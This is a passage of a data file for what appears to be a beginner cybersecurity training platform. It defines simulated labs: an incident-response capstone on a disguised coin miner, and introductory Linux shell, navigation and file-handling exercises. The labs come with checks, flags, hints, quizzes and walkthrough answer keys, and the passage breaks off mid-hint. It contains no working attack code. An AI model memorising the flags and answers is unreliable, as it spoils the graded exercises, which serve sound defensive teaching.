data. And a CPU at 80%."}],success:"Clear, complete and backed by evidence. Mira gets her laptop back.",flag:"SHELLSCHOOL{case_closed_ws07}"},checks:[{id:"sort",title:"Find the process using the most CPU",detail:"Sort by the CPU column.",type:"simulated_state",condition:"tm.sorted",titleHtml:"Find the process using the most CPU",detailHtml:"Sort by the CPU column."},{id:"name",title:"Open its details. Check the name, the path and the publisher",type:"simulated_state",condition:"tm.props:svch0st.exe",titleHtml:"Open its details. Check the name, the path and the publisher"},{id:"hexd",title:"Look inside the program with the Hex Viewer",detail:"Open its folder, then right-click the file.",type:"simulated_state",condition:"hex.open == svch0st.exe",titleHtml:"Look inside the program with the Hex Viewer",detailHtml:"Open its folder, then right-click the file."},{id:"flag1",title:"Find the flag in its data",type:"flag_submitted",flag_id:"flag-1",titleHtml:"Find the flag in its data"},{id:"stop",title:"Stop it, and make sure it stays stopped",detail:"If you only end the process, something starts it again.",type:"simulated_state",condition:"noproc(svch0st.exe) && noproc(powershell.exe)",titleHtml:"Stop it, and make sure it stays stopped",detailHtml:"If you only end the process, something starts it again."},{id:"su",title:"Remove the way it starts with the computer",type:"simulated_state",condition:"startup.off:System Updater == true",titleHtml:"Remove the way it starts with the computer"},{id:"rm",title:"Delete the program",type:"simulated_state",condition:"gone(/C/Users/mira/AppData/Roaming/Updater/svch0st.exe)",titleHtml:"Delete the program"},{id:"rep",title:"Submit the incident report",type:"simulated_state",condition:"report.ok",titleHtml:"Submit the incident report"}],flags:[{id:"flag-1",value:"SHELLSCHOOL{one_zero_too_many}",points:100,awarded_for:"Reading the configuration inside a coin miner"}],hints:[{unlocks_after_seconds:60,cost_points:5,text:"svch0st.exe is spelled with a zero. The real one has an o, and lives in System32.",html:"svch0st.exe is spelled with a zero. The real one has an o, and lives in System32."},{unlocks_after_seconds:120,cost_points:5,text:"Right-click the process and choose Open file location. There you can open the program in the Hex Viewer and search for SHELLSCHOOL.",html:"Right-click the process and choose Open file location. There you can open the program in the Hex Viewer and search for SHELLSCHOOL."},{unlocks_after_seconds:200,cost_points:10,text:"A hidden powershell.exe restarts it. End powershell.exe with End process tree, then both are gone. Turn off System Updater on the Start-up apps tab, and delete the file from its folder.",html:"A hidden powershell.exe restarts it. End powershell.exe with End process tree, then both are gone. Turn off System Updater on the Start-up apps tab, and delete the file from its folder."}],quiz:[{id:"q1",prompt:"Why was ending the process not enough?",options:["Task Manager was broken","It was a system process","The CPU was too fast","Its parent was watching and started it again"],correct:3,explanation:"Stop the parent first or end the whole tree. Then remove what starts it at sign-in.",promptHtml:"Why was ending the process not enough?",optionsHtml:["Task Manager was broken","It was a system process","The CPU was too fast","Its parent was watching and started it again"],explHtml:"Stop the parent first or end the whole tree. Then remove what starts it at sign-in."},{id:"q2",prompt:"What would you do before cleaning a real machine?",options:["Delete the user","Nothing","Restart it straight away","Take it off the network and keep evidence such as memory, disk and logs"],correct:3,explanation:"Restarting and deleting destroy evidence. Contain first and collect and then clean.",promptHtml:"What would you do before cleaning a real machine?",optionsHtml:["Delete the user","Nothing","Restart it straight away","Take it off the network and keep evidence such as memory, disk and logs"],explHtml:"Restarting and deleting destroy evidence. Contain first and collect and then clean."},{id:"q3",prompt:"How did it most likely get in?",options:["Mira opened a fake invoice that ran a hidden command","A cosmic ray","Through the keyboard","Through the fan"],correct:0,explanation:"Document, then shell, then malware. It is one of the most common chains there is.",promptHtml:"How did it most likely get in?",optionsHtml:["Mira opened a fake invoice that ran a hidden command","A cosmic ray","Through the keyboard","Through the fan"],explHtml:"Document, then shell, then malware. It is one of the most common chains there is."}],walk:`<ol>
<li>In Task Manager, sort by CPU. <code>svch0st.exe</code> uses almost 80%.</li>
<li>Open its details: unknown publisher, in <code>AppData\\Roaming\\Updater</code>, started by <code>powershell.exe</code>.</li>
<li>Open the details of <code>powershell.exe</code>: started by <code>docwriter.exe</code>.</li>
<li>Right-click <code>svch0st.exe</code> and choose Open file location. Open <code>config.ini</code>: the server is 203.0.113.50.</li>
<li>Right-click the program and open it in the Hex Viewer. Search for SHELLSCHOOL.</li>
<li>In Task Manager, right-click <code>powershell.exe</code> and choose End process tree.</li>
<li>On Start-up apps, turn off System Updater.</li>
<li>In the Updater folder, delete <code>svch0st.exe</code>.</li>
<li>Open Incident Report and fill it in.</li>
</ol>
`,lessonHtml:`<h2>The situation</h2>
<p>It is 09:14 on Wednesday. Mira from operations opened an invoice this morning. Since then the fan has not stopped and everything takes forever. You have her laptop in front of you.</p>
<p>This is a <strong>capstone</strong>: fewer instructions, more thinking. You have already used every tool you need.</p>
<h2>How analysts work</h2>
<ol>
<li><strong>Look before you touch.</strong> What is running? What is unusual?</li>
<li><strong>Follow the chain.</strong> For each odd process: where is the file, who started it, what is it doing?</li>
<li><strong>Confirm.</strong> Do not trust names. Check the bytes, the publisher and the behaviour.</li>
<li><strong>Contain and remove.</strong> Stop the whole chain, then remove what brings it back.</li>
<li><strong>Write it down.</strong> A finding nobody can read is a finding nobody will fix.</li>
</ol>
<h2>Things worth knowing</h2>
<ul>
<li><strong>Lookalike names.</strong> A zero for an o, <code>rn</code> for <code>m</code>, a capital I for a small l. Copy a name into the Hex Viewer when in doubt.</li>
<li><strong>Watchdogs.</strong> Malware often runs in pairs. Each one restarts the other.</li>
<li><strong>Coin miners.</strong> They use your CPU and electricity to earn cryptocurrency for someone else. They are noisy. Quieter malware is worse.</li>
<li><strong>Living off the land.</strong> Attackers like tools that are already installed, such as PowerShell, because they look normal.</li>
</ul>
<h2>Further reading</h2>
<ul>
<li><a href="https://csrc.nist.gov/pubs/sp/800/61/r3/final" target="_blank" rel="noopener noreferrer">NIST SP 800-61 Rev. 3: Incident Response Recommendations</a></li>
<li><a href="https://attack.mitre.org/techniques/T1496/" target="_blank" rel="noopener noreferrer">MITRE ATT&amp;CK T1496: Resource Hijacking</a></li>
</ul>
`,module:"01-how-computers-work"}]},{id:"02-linux-101",number:2,title:"Linux 101",tagline:"From your first command to finding an intruder in the logs.",skills:["Terminal","Files","Text processing","Permissions","Processes","Scripting","Networking commands"],summary:"Most of the internet runs on Linux, and most security tools do too. These labs cover the commands you will use every day, and end with a break-in to investigate.",labs:[{schema_version:1,id:"01-meet-the-shell",title:"Meet the shell",summary:"Your first commands, how to get help for any command, and the keys that make you fast.",track:"core",difficulty:"beginner",estimated_minutes:20,tags:["linux","shell","terminal","man"],objectives:["Run commands and read their output","Find help without leaving the terminal","Use history and tab completion"],standards:{mitre_attack:["T1059.004","T1033","T1082"]},lesson:"lesson.md",desktop:{machine:"linux",apps:["terminal","files","guide"],open:["terminal"]},checks:[{id:"who",title:"Ask the computer who you are",detail:"Type `whoami` and press Enter.",type:"simulated_state",condition:"ran(whoami)",titleHtml:"Ask the computer who you are",detailHtml:"Type <code>whoami</code> and press Enter."},{id:"host",title:"What is this computer called?",detail:"The command is `hostname`.",type:"answer_submitted",prompt:"Host name",accept:["files01"],titleHtml:"What is this computer called?",detailHtml:"The command is <code>hostname</code>."},{id:"up",title:"How many days has it been running?",detail:"Try `uptime`.",type:"answer_submitted",prompt:"Days",accept:["41","41 days"],titleHtml:"How many days has it been running?",detailHtml:"Try <code>uptime</code>."},{id:"cal",title:"Which weekday is 25 December 2026?",detail:"`cal` takes a month and a year.",type:"answer_submitted",prompt:"Weekday",accept:["Friday","Fri"],titleHtml:"Which weekday is 25 December 2026?",detailHtml:"<code>cal</code> takes a month and a year."},{id:"echo",title:"Make the computer say your name",detail:"`echo` prints whatever you give it.",type:"simulated_state",condition:"typed(/^echo\\s+\\S/)",titleHtml:"Make the computer say your name",detailHtml:"<code>echo</code> prints whatever you give it."},{id:"man",title:"Read the manual for `ls`. Which option sorts by size?",detail:"Type `man ls`. Scroll with the arrow keys or Space, search with `/`, leave with `q`.",type:"answer_submitted",prompt:"Option",accept:["-S","S","ls -S"],titleHtml:"Read the manual for <code>ls</code>. Which option sorts by size?",detailHtml:"Type <code>man ls</code>. Scroll with the arrow keys or Space, search with <code>/</code>, leave with <code>q</code>."},{id:"apr",title:"You need a checksum, but do not know the command. Search the manuals",detail:"`apropos` searches every manual for a word.",type:"simulated_state",condition:"ran(apropos) || typed(/^man -k/)",titleHtml:"You need a checksum, but do not know the command. Search the manuals",detailHtml:"<code>apropos</code> searches every manual for a word."},{id:"tab",title:"Read welcome.txt without typing the whole name",detail:"Type `cat wel`, then press Tab.",type:"simulated_state",condition:"tab && read(/home/learner/welcome.txt)",titleHtml:"Read welcome.txt without typing the whole name",detailHtml:"Type <code>cat wel</code>, then press Tab."},{id:"hist",title:"Bring back an old command with the up arrow and run it",type:"simulated_state",condition:"history-arrow",titleHtml:"Bring back an old command with the up arrow and run it"},{id:"stop",title:"Run `yes`, then stop it",detail:"It never ends by itself. Hold Ctrl and press C.",type:"simulated_state",condition:"tried(/^yes/) && ctrlc",titleHtml:"Run <code>yes</code>, then stop it",detailHtml:"It never ends by itself. Hold Ctrl and press C."},{id:"list",title:"List everything you typed, then clear the screen",detail:"`history`, then `clear` or Ctrl+L.",type:"simulated_state",condition:"ran(history) && (ran(clear) || ctrll)",titleHtml:"List everything you typed, then clear the screen",detailHtml:"<code>history</code>, then <code>clear</code> or Ctrl+L."}],flags:[],hints:[{unlocks_after_seconds:30,cost_points:5,text:"Click inside the terminal first. Commands are case-sensitive, so type them in small letters.",html:"Click inside the terminal first. Commands are case-sensitive, so type them in small letters."},{unlocks_after_seconds:90,cost_points:5,text:"`uptime` prints a line that starts with the time, then the number of days. `cal 12 2026` shows December.",html:"<code>uptime</code> prints a line that starts with the time, then the number of days. <code>cal 12 2026</code> shows December."},{unlocks_after_seconds:150,cost_points:10,text:"In the manual for ls, the line `-S` says largest first. Type `apropos checksum` for the search.",html:"In the manual for ls, the line <code>-S</code> says largest first. Type <code>apropos checksum</code> for the search."}],quiz:[{id:"q1",prompt:"In `ls -l /etc`, what is `-l`?",options:["An argument naming what to work on","The prompt","The command","An option that changes how the command works"],correct:3,explanation:"Command first, then options, then arguments.",promptHtml:"In <code>ls -l /etc</code>, what is <code>-l</code>?",optionsHtml:["An argument naming what to work on","The prompt","The command","An option that changes how the command works"],explHtml:"Command first, then options, then arguments."},{id:"q2",prompt:"What does the $ at the end of the prompt mean?",options:["Commands cost money","You are a normal user. Root usually gets a hash sign","The shell is busy","The last command failed"],correct:1,explanation:"When you see a hash sign you are root and nothing will ask if you are sure.",promptHtml:"What does the $ at the end of the prompt mean?",optionsHtml:["Commands cost money","You are a normal user. Root usually gets a hash sign","The shell is busy","The last command failed"],explHtml:"When you see a hash sign you are root and nothing will ask if you are sure."},{id:"q3",prompt:"A program has frozen your terminal. What do you press first?",options:["The power button","Escape","Ctrl+Alt+Delete","Ctrl+C"],correct:3,explanation:"Ctrl+C sends the interrupt signal to the program in the foreground.",promptHtml:"A program has frozen your terminal. What do you press first?",optionsHtml:["The power button","Escape","Ctrl+Alt+Delete","Ctrl+C"],explHtml:"Ctrl+C sends the interrupt signal to the program in the foreground."},{id:"q4",prompt:"Why do attackers read a user's shell history?",options:["For fun","It may hold passwords, server names and paths that were typed on the command line","To slow the computer down","They cannot"],correct:1,explanation:"Never type a password as part of a command. It is saved to the history file.",promptHtml:"Why do attackers read a user&#39;s shell history?",optionsHtml:["For fun","It may hold passwords, server names and paths that were typed on the command line","To slow the computer down","They cannot"],explHtml:"Never type a password as part of a command. It is saved to the history file."}],walk:`<ol>
<li><code>whoami</code>, then <code>hostname</code>: files01.</li>
<li><code>uptime</code>: up 41 days.</li>
<li><code>cal 12 2026</code>: the 25th is a Friday.</li>
<li><code>echo hello</code>.</li>
<li><code>man ls</code>: the option is <code>-S</code>. Press <code>q</code>.</li>
<li><code>apropos checksum</code>.</li>
<li>Type <code>cat wel</code>, press Tab, press Enter.</li>
<li>Press the up arrow, then Enter.</li>
<li><code>yes</code>, then Ctrl+C.</li>
<li><code>history</code>, then <code>clear</code>.</li>
</ol>
`,lessonHtml:`<h2>What you&#39;ll learn</h2>
<ul>
<li>How to read a prompt and build a command</li>
<li>Where to find help for any command</li>
<li>The keys that save the most time</li>
</ul>
<h2>What is a shell?</h2>
<p>The <strong>terminal</strong> is the window. The <strong>shell</strong> is the program inside it that reads what you type, starts other programs and shows you what they say. On most Linux systems that shell is <strong>bash</strong>.</p>
<p>It looks old. It is still the fastest way to tell a computer exactly what you want, and it works the same on a server on the other side of the world.</p>
<h2>Reading the prompt</h2>
<p><code>learner@files01:~$</code> tells you four things: who you are, which computer you are on, which folder you are in (<code>~</code> means your home), and that you are a normal user (<code>$</code>). Root gets <code>#</code>.</p>
<h2>Shape of a command</h2>
<p><code>command  options  arguments</code></p>
<p><code>ls -l /etc</code> runs <code>ls</code>, with the option <code>-l</code> (long listing), on the argument <code>/etc</code>. Short options can be joined: <code>ls -l -a</code> is the same as <code>ls -la</code>. Long ones use two dashes: <code>ls --all</code>.</p>
<h2>Commands in this lab</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>whoami</code></td>
<td>Prints your user name</td>
</tr>
<tr>
<td><code>hostname</code></td>
<td>Prints the computer&#39;s name</td>
</tr>
<tr>
<td><code>uname -a</code></td>
<td>Prints the kernel version and more</td>
</tr>
<tr>
<td><code>uptime</code></td>
<td>How long it has been running, and how busy it is</td>
</tr>
<tr>
<td><code>date</code>, <code>cal</code></td>
<td>The time, and a calendar</td>
</tr>
<tr>
<td><code>echo</code></td>
<td>Prints its arguments</td>
</tr>
<tr>
<td><code>history</code></td>
<td>Everything you typed</td>
</tr>
<tr>
<td><code>clear</code></td>
<td>Empties the screen</td>
</tr>
<tr>
<td><code>exit</code></td>
<td>Leaves the shell</td>
</tr>
</tbody></table></div>
<h2>Getting help</h2>
<ul>
<li><code>man ls</code> opens the full manual. <code>q</code> leaves, <code>/word</code> searches, <code>n</code> jumps to the next match.</li>
<li><code>ls --help</code> prints a short version.</li>
<li><code>whatis ls</code> gives one line.</li>
<li><code>apropos copy</code> searches all manuals when you do not know the name.</li>
<li><code>type cd</code> tells you whether something is a program or part of the shell itself.</li>
</ul>
<h2>Keys worth learning today</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Key</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>Tab</code></td>
<td>Completes a name. Twice shows the choices</td>
</tr>
<tr>
<td><code>↑</code> <code>↓</code></td>
<td>Older and newer commands</td>
</tr>
<tr>
<td><code>Ctrl+C</code></td>
<td>Stops the running program</td>
</tr>
<tr>
<td><code>Ctrl+L</code></td>
<td>Clears the screen</td>
</tr>
<tr>
<td><code>Ctrl+A</code>, <code>Ctrl+E</code></td>
<td>Start and end of the line</td>
</tr>
<tr>
<td><code>Ctrl+U</code>, <code>Ctrl+K</code></td>
<td>Cut everything before or after the cursor</td>
</tr>
<tr>
<td><code>Ctrl+R</code></td>
<td>Search your history</td>
</tr>
<tr>
<td><code>!!</code></td>
<td>The last command, as in <code>sudo !!</code></td>
</tr>
</tbody></table></div>
<h2>Further reading</h2>
<ul>
<li><a href="https://www.gnu.org/software/bash/manual/" target="_blank" rel="noopener noreferrer">GNU Bash manual</a></li>
</ul>
`,module:"02-linux-101"},{schema_version:1,id:"02-finding-your-way",title:"Finding your way around",summary:"One big tree of folders. Learn to move through it, list it properly and spot what is hidden.",track:"core",difficulty:"beginner",estimated_minutes:20,tags:["linux","filesystem","navigation"],objectives:["Move with absolute and relative paths","List files by size and date and hidden status","Know what the main folders are for"],standards:{mitre_attack:["T1083","T1564.001"]},lesson:"lesson.md",desktop:{machine:"linux",apps:["terminal","files","guide"],open:["terminal"],files:[{path:"/home/learner/.attic/letter.txt",content:`You looked where most people do not.
Names that start with a dot are left out of a normal listing.

SHELLSCHOOL{dots_hide_names}
`,age:3},{path:"/home/learner/.attic/old-keys.txt",content:`Nothing here any more.
`,age:3}]},checks:[{id:"pwd",title:"Ask which folder you are in",detail:"`pwd` stands for print working directory.",type:"simulated_state",condition:"ran(pwd)",titleHtml:"Ask which folder you are in",detailHtml:"<code>pwd</code> stands for print working directory."},{id:"root",title:"Go to the top of the tree and list it",detail:"The top is called `/`.",type:"simulated_state",condition:"listed(/) || typed(/^ls.* \\/$/)",titleHtml:"Go to the top of the tree and list it",detailHtml:"The top is called <code>/</code>."},{id:"abs",title:"Go to `/var/log` using its full path",type:"simulated_state",condition:"typed(/^cd \\/var\\/log\\/?$/)",titleHtml:"Go to <code>/var/log</code> using its full path"},{id:"big",title:"Which is the largest file in this folder?",detail:"Combine three options of `ls`: long, human sizes, sort by size.",type:"answer_submitted",prompt:"File name",accept:["auth.log"],titleHtml:"Which is the largest file in this folder?",detailHtml:"Combine three options of <code>ls</code>: long, human sizes, sort by size."},{id:"rel",title:"Go up two folders in one step",detail:"`..` means the folder above.",type:"simulated_state",condition:"typed(/^cd \\.\\.\\/\\.\\.\\/?$/)",titleHtml:"Go up two folders in one step",detailHtml:"<code>..</code> means the folder above."},{id:"dash",title:"Jump back to where you were",detail:"`cd -` goes to the previous folder.",type:"simulated_state",condition:"typed(/^cd -$/)",titleHtml:"Jump back to where you were",detailHtml:"<code>cd -</code> goes to the previous folder."},{id:"home",title:"Go home in the fewest keys",type:"simulated_state",condition:"typed(/^cd( ~\\/?)?$/)",titleHtml:"Go home in the fewest keys"},{id:"hid",title:"Your home has a hidden folder. Find it and read the letter inside",detail:"`ls -a` shows names that start with a dot.",type:"flag_submitted",flag_id:"flag-1",titleHtml:"Your home has a hidden folder. Find it and read the letter inside",detailHtml:"<code>ls -a</code> shows names that start with a dot."},{id:"tree",title:"How many files are there under `/srv`, counting all folders?",detail:"`tree` draws the whole thing and counts for you.",type:"answer_submitted",prompt:"Files",accept:["5","five"],titleHtml:"How many files are there under <code>/srv</code>, counting all folders?",detailHtml:"<code>tree</code> draws the whole thing and counts for you."},{id:"stack",title:"Visit `/etc` with `pushd`, then come back with `popd`",type:"simulated_state",condition:"typed(/^pushd /) && ran(popd)",titleHtml:"Visit <code>/etc</code> with <code>pushd</code>, then come back with <code>popd</code>"},{id:"hier",title:"Which top-level folder holds system-wide settings?",type:"answer_submitted",prompt:"Folder",accept:["/etc","etc","/etc/"],titleHtml:"Which top-level folder holds system-wide settings?"}],flags:[{id:"flag-1",value:"SHELLSCHOOL{dots_hide_names}",points:100,awarded_for:"Finding a hidden folder"}],hints:[{unlocks_after_seconds:40,cost_points:5,text:"`cd /` goes to the top. `ls` on its own lists the folder you are in.",html:"<code>cd /</code> goes to the top. <code>ls</code> on its own lists the folder you are in."},{unlocks_after_seconds:90,cost_points:5,text:"`ls -lhS` lists the largest file first. `cd ../..` goes up two folders.",html:"<code>ls -lhS</code> lists the largest file first. <code>cd ../..</code> goes up two folders."},{unlocks_after_seconds:150,cost_points:10,text:"`ls -a ~` shows a folder called .attic. Then `cat ~/.attic/letter.txt`.",html:"<code>ls -a ~</code> shows a folder called .attic. Then <code>cat ~/.attic/letter.txt</code>."}],quiz:[{id:"q1",prompt:"You are in /home/learner. Where does `cd ../priya` take you?",options:["/priya","Nowhere","/home/priya","/home/learner/priya"],correct:2,explanation:"Up one to /home and then down into priya.",promptHtml:"You are in /home/learner. Where does <code>cd ../priya</code> take you?",optionsHtml:["/priya","Nowhere","/home/priya","/home/learner/priya"],explHtml:"Up one to /home and then down into priya."},{id:"q2",prompt:"What makes /var/log an absolute path?",options:["It is a folder","It has no spaces","It is long","It starts with a slash"],correct:3,explanation:"An absolute path starts at the top of the tree and works from anywhere.",promptHtml:"What makes /var/log an absolute path?",optionsHtml:["It is a folder","It has no spaces","It is long","It starts with a slash"],explHtml:"An absolute path starts at the top of the tree and works from anywhere."},{id:"q3",prompt:"Is a file whose name starts with a dot protected?",options:["Yes, nobody can read it","No, it is only left out of normal listings","Yes, only root can see it","It is encrypted"],correct:1,explanation:"Hidden is not protected. Attackers use dot names because people forget to look.",promptHtml:"Is a file whose name starts with a dot protected?",optionsHtml:["Yes, nobody can read it","No, it is only left out of normal listings","Yes, only root can see it","It is encrypted"],explHtml:"Hidden is not protected. Attackers use dot names because people forget to look."},{id:"q4",prompt:"Where would you look first for log files?",options:["/var/log","/home","/bin","/dev"],correct:0,explanation:"/var holds data that changes while the system runs, and logs are the best example.",promptHtml:"Where would you look first for log files?",optionsHtml:["/var/log","/home","/bin","/dev"],explHtml:"/var holds data that changes while the system runs, and logs are the best example."}],walk:`<ol>
<li><code>pwd</code></li>
<li><code>cd /</code>, then <code>ls</code></li>
<li><code>cd /var/log</code>, then <code>ls -lhS</code>: auth.log is the largest.</li>
<li><code>cd ../..</code></li>
<li><code>cd -</code></li>
<li><code>cd</code></li>
<li><code>ls -a</code>, then <code>cat .attic/letter.txt</code></li>
<li><code>tree /srv</code>: 5 files.</li>
<li><code>pushd /etc</code>, then <code>popd</code></li>
<li>The settings live in <code>/etc</code>.</li>
</ol>
`,lessonHtml:`<h2>What you&#39;ll learn</h2>
<ul>
<li>How Linux arranges everything in one tree</li>
<li>How to move and look around quickly</li>
<li>What a listing is really telling you</li>
</ul>
<h2>One tree</h2>
<p>There are no drive letters. Everything hangs from one folder called <strong>root</strong>, written <code>/</code>. Other disks are attached somewhere inside the tree.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Folder</th>
<th>Holds</th>
</tr>
</thead>
<tbody><tr>
<td><code>/etc</code></td>
<td>Settings for the whole system</td>
</tr>
<tr>
<td><code>/home</code></td>
<td>A folder for each person</td>
</tr>
<tr>
<td><code>/root</code></td>
<td>The home of the root user</td>
</tr>
<tr>
<td><code>/var</code></td>
<td>Data that changes: logs, caches, queues</td>
</tr>
<tr>
<td><code>/usr</code></td>
<td>Installed programs and libraries</td>
</tr>
<tr>
<td><code>/bin</code>, <code>/sbin</code></td>
<td>Links to programs in <code>/usr</code></td>
</tr>
<tr>
<td><code>/opt</code></td>
<td>Extra software</td>
</tr>
<tr>
<td><code>/srv</code></td>
<td>Data this server hands out</td>
</tr>
<tr>
<td><code>/tmp</code></td>
<td>Temporary files. Anyone can write here</td>
</tr>
<tr>
<td><code>/dev</code></td>
<td>Devices, shown as files</td>
</tr>
<tr>
<td><code>/proc</code>, <code>/sys</code></td>
<td>Live information from the kernel, shown as files</td>
</tr>
<tr>
<td><code>/boot</code></td>
<td>The kernel and boot loader</td>
</tr>
<tr>
<td><code>/mnt</code>, <code>/media</code></td>
<td>Places to attach other disks</td>
</tr>
</tbody></table></div>
<h2>Paths</h2>
<p>An <strong>absolute</strong> path starts with <code>/</code> and works from anywhere: <code>/var/log/syslog</code>.
A <strong>relative</strong> path starts from where you are: <code>log/syslog</code>, if you are in <code>/var</code>.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Short form</th>
<th>Means</th>
</tr>
</thead>
<tbody><tr>
<td><code>.</code></td>
<td>This folder</td>
</tr>
<tr>
<td><code>..</code></td>
<td>The folder above</td>
</tr>
<tr>
<td><code>~</code></td>
<td>Your home</td>
</tr>
<tr>
<td><code>~priya</code></td>
<td>Priya&#39;s home</td>
</tr>
<tr>
<td><code>-</code></td>
<td>The previous folder, for <code>cd</code></td>
</tr>
</tbody></table></div>
<h2>Commands</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>pwd</code></td>
<td>Where am I?</td>
</tr>
<tr>
<td><code>cd</code></td>
<td>Go somewhere. With nothing after it, go home</td>
</tr>
<tr>
<td><code>ls</code></td>
<td>List a folder</td>
</tr>
<tr>
<td><code>tree</code></td>
<td>Draw a folder and everything below it. <code>-L 2</code> limits the depth</td>
</tr>
<tr>
<td><code>pushd</code>, <code>popd</code>, <code>dirs</code></td>
<td>Remember folders on a stack, and go back</td>
</tr>
<tr>
<td><code>realpath</code></td>
<td>Turn any path into a full one</td>
</tr>
<tr>
<td><code>readlink</code></td>
<td>Show where a link points</td>
</tr>
<tr>
<td><code>basename</code>, <code>dirname</code></td>
<td>The last part of a path, or all but the last</td>
</tr>
</tbody></table></div>
<h2>Reading <code>ls -l</code></h2>
<p><code>-rw-r----- 1 syslog adm 86742 Nov 18 08:59 auth.log</code></p>
<p>Type and permissions, number of names, owner, group, size, date, name. The first letter is the type: <code>-</code> file, <code>d</code> folder, <code>l</code> link.</p>
<p>Useful options: <code>-a</code> hidden too, <code>-h</code> readable sizes, <code>-t</code> newest first, <code>-S</code> largest first, <code>-r</code> reverse, <code>-R</code> with subfolders, <code>-d</code> the folder itself.</p>
<h2>Further reading</h2>
<ul>
<li><a href="https://refspecs.linuxfoundation.org/FHS_3.0/fhs/index.html" target="_blank" rel="noopener noreferrer">Filesystem Hierarchy Standard</a></li>
<li><a href="https://attack.mitre.org/techniques/T1564/001/" target="_blank" rel="noopener noreferrer">MITRE ATT&amp;CK T1564.001: Hidden Files and Directories</a></li>
</ul>
`,module:"02-linux-101"},{schema_version:1,id:"03-files-and-folders",title:"Make, move and remove",summary:"Turn a messy inbox into a tidy case folder, and handle the file names that trip everyone up.",track:"core",difficulty:"beginner",estimated_minutes:25,tags:["linux","files","globbing","links"],objectives:["Create copy move and delete safely","Use wildcards and braces","Explain links and inodes"],standards:{mitre_attack:["T1070.004","T1036.008"]},lesson:"lesson.md",desktop:{machine:"linux",apps:["terminal","files","guide"],open:["terminal"],files:[{path:"/home/learner/inbox/door.log",content:`07:58 badge 1140 berth 4 opened
08:02 badge 1140 berth 4 closed
02:13 badge 0000 berth 4 opened
`},{path:"/home/learner/inbox/gate.log",content:`06:10 gate north open
18:40 gate north closed
`},{path:"/home/learner/inbox/crane.log",content:`crane 2 idle
crane 2 lift 14 t
`},{path:"/home/learner/inbox/photo.jpg",binary:!0,content:"ÿØÿà\0JFIF\0%NOISE4%"},{path:"/home/learner/inbox/meeting notes.txt",content:`Berth 4 door opened at 02:13 with badge 0000.
Nobody has badge 0000.
`},{path:"/home/learner/inbox/-old.txt",content:`delete me if you can
`},{path:"/home/learner/inbox/mystery",binary:!0,content:`PNG\r

\0\0\0\rIHDR\0\0\0\0à\b\0\0\0%NOISE3%`},{path:"/home/learner/inbox/tmp/a.tmp",content:`x
`},{path:"/home/learner/inbox/tmp/b.tmp",content:`x
`},{path:"/home/learner/inbox/empty",dir:!0}]},checks:[{id:"mk",title:"In your home, make a folder `case` with `logs`, `notes` and `evidence` inside",detail:"One command can do it: `mkdir -p` with braces, like `x/{a,b}`.",type:"simulated_state",condition:"isdir(/home/learner/case/logs) && isdir(/home/learner/case/notes) && isdir(/home/learner/case/evidence)",titleHtml:"In your home, make a folder <code>case</code> with <code>logs</code>, <code>notes</code> and <code>evidence</code> inside",detailHtml:"One command can do it: <code>mkdir -p</code> with braces, like <code>x/{a,b}</code>."},{id:"touch",title:"Create an empty file `case/notes/day1.txt`",type:"simulated_state",condition:"exists(/home/learner/case/notes/day1.txt)",titleHtml:"Create an empty file <code>case/notes/day1.txt</code>"},{id:"cp",title:"Copy all three log files from `inbox` to `case/logs` in one command",detail:"`*.log` matches every name that ends in .log.",type:"simulated_state",condition:"typed(/^cp .*\\*/) && exists(/home/learner/case/logs/door.log) && exists(/home/learner/case/logs/gate.log) && exists(/home/learner/case/logs/crane.log) && exists(/home/learner/inbox/door.log)",titleHtml:"Copy all three log files from <code>inbox</code> to <code>case/logs</code> in one command",detailHtml:"<code>*.log</code> matches every name that ends in .log."},{id:"mv",title:"Move `photo.jpg` to `case/evidence` and name it `door.jpg`",type:"simulated_state",condition:"exists(/home/learner/case/evidence/door.jpg) && gone(/home/learner/inbox/photo.jpg)",titleHtml:"Move <code>photo.jpg</code> to <code>case/evidence</code> and name it <code>door.jpg</code>"},{id:"sp",title:"Copy the file with a space in its name to `case/notes`",detail:"The shell splits words at spaces, so use quotes.",type:"simulated_state",condition:"exists(/home/learner/case/notes/meeting notes.txt)",titleHtml:"Copy the file with a space in its name to <code>case/notes</code>",detailHtml:"The shell splits words at spaces, so use quotes."},{id:"what",title:"`inbox/mystery` has no ending. What kind of picture is it?",detail:"Ask `file`.",type:"answer_submitted",prompt:"Format",accept:["PNG","PNG image",".png","PNG image data"],titleHtml:"<code>inbox/mystery</code> has no ending. What kind of picture is it?",detailHtml:"Ask <code>file</code>."},{id:"rmd",title:"Remove the empty folder with `rmdir`, and `inbox/tmp` with everything in it",type:"simulated_state",condition:"typed(/^rmdir /) && gone(/home/learner/inbox/empty) && gone(/home/learner/inbox/tmp)",titleHtml:"Remove the empty folder with <code>rmdir</code>, and <code>inbox/tmp</code> with everything in it"},{id:"dash",title:"Delete the file called `-old.txt`",detail:"`rm` thinks a name that starts with a dash is an option.",type:"simulated_state",condition:"gone(/home/learner/inbox/-old.txt)",titleHtml:"Delete the file called <code>-old.txt</code>",detailHtml:"<code>rm</code> thinks a name that starts with a dash is an option."},{id:"ln",title:"Make a link called `today` in your home that points to `case/notes/day1.txt`",type:"simulated_state",condition:"islink(/home/learner/today)",titleHtml:"Make a link called <code>today</code> in your home that points to <code>case/notes/day1.txt</code>"},{id:"hard",title:"Give `case/logs/door.log` a second name, `case/evidence/door.log`, with a hard link",detail:"Then compare them with `ls -li`. Same inode, same file.",type:"simulated_state",condition:"typed(/^ln (?!.*-s)/) && exists(/home/learner/case/evidence/door.log)",titleHtml:"Give <code>case/logs/door.log</code> a second name, <code>case/evidence/door.log</code>, with a hard link",detailHtml:"Then compare them with <code>ls -li</code>. Same inode, same file."},{id:"bak",title:"Copy the whole `case` folder to `case-backup`",type:"simulated_state",condition:"exists(/home/learner/case-backup/logs/door.log)",titleHtml:"Copy the whole <code>case</code> folder to <code>case-backup</code>"}],flags:[],hints:[{unlocks_after_seconds:40,cost_points:5,text:"`mkdir -p case/{logs,notes,evidence}` makes all four folders.",html:"<code>mkdir -p case/{logs,notes,evidence}</code> makes all four 